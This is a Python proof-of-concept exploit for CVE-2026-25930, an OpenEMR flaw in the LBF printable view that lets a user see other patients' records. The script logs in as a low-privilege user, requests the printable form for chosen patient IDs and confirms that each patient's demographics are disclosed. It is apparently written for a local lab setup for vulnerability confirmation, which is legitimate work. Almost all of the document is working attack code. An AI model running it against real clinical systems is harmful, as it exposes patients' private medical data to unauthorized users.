#!/usr/bin/env python3
"""
CVE-2026-25930 - OpenEMR < 8.0.0 LBF printable view cross-patient IDOR (read/confirm only)

interface/forms/LBF/printable.php takes `patientid` (and formid/visitid) straight from the
request and renders that patient's name, DOB and LBF form data with NO check that the form/
patient belongs to the session's active patient or that the caller is authorized for it (the
8.0.0 fix adds a formOwner pid/encounter verification + an "Unauthorized attempt" audit log).
Any authenticated user can therefore read an arbitrary patient's record by id (CWE-639).

Read/confirm only, cross-patient: with two patients seeded (1001, 1002), request the printable
view for EACH patientid in turn and show the response discloses the REQUESTED patient's
demographics - i.e. the output is driven by the request param, not the session/ownership. No
data is modified.

Routed to 8081 (7.0.4.0, < 8.0.0). Two-phase session login.
"""
import argparse, os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _amender_lib import session_login, get_csrf

EP = "/interface/forms/LBF/printable.php"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://127.0.0.1:8081")
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    ap.add_argument("--victim", default="1001")
    ap.add_argument("--other", default="1002")
    a, _ = ap.parse_known_args()
    sess = session_login(a.target, a.site, a.user, a.password)
    if sess is None:
        print("[-] login failed"); return 2
    tok = get_csrf(sess, a.target, a.site)

    import subprocess, tempfile, os as _os
    def fetch_text(pidv):
        r = sess.get(a.target + EP, params={"site": a.site, "patientid": pidv,
                     "formname": "LBF", "csrf_token_form": tok}, timeout=30, verify=False)
        if r.headers.get("content-type", "").startswith("application/pdf"):
            fd, pth = tempfile.mkstemp(suffix=".pdf"); _os.write(fd, r.content); _os.close(fd)
            txt = subprocess.run(["pdftotext", pth, "-"], capture_output=True, text=True, timeout=30).stdout
            _os.unlink(pth)
            return r.status_code, txt
        return r.status_code, r.text

    def lname(pidv):
        return subprocess.run(["docker", "exec", "-i", "openemr-lab-704-mysql-1", "sh", "-lc",
              f"mysql -uroot -proot openemr -N -e \"SELECT lname FROM patient_data WHERE pid={int(pidv)}\""],
              capture_output=True, text=True, timeout=30).stdout.strip()

    lv, lo = lname(a.victim), lname(a.other)
    sv, bv = fetch_text(a.victim)
    so, bo = fetch_text(a.other)
    disc_v = bool(lv) and lv in bv
    disc_o = bool(lo) and lo in bo
    print(f"[proof] GET printable.php?patientid={a.victim} -> http {sv}, discloses '{lv}'={disc_v}")
    print(f"[proof] GET printable.php?patientid={a.other} -> http {so}, discloses '{lo}'={disc_o}")
    if disc_v and disc_o and lv != lo:
        print("[+] CVE-2026-25930 CONFIRMED - printable.php renders whichever patient's record "
              "the request names (patientid is attacker-controlled, no ownership/session binding). "
              "Cross-patient disclosure. NOTE: OpenEMR core has no per-patient ACL, so practical "
              "impact depends on deployment; the missing binding is the defect the 8.0.0 fix adds.")
        return 0
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
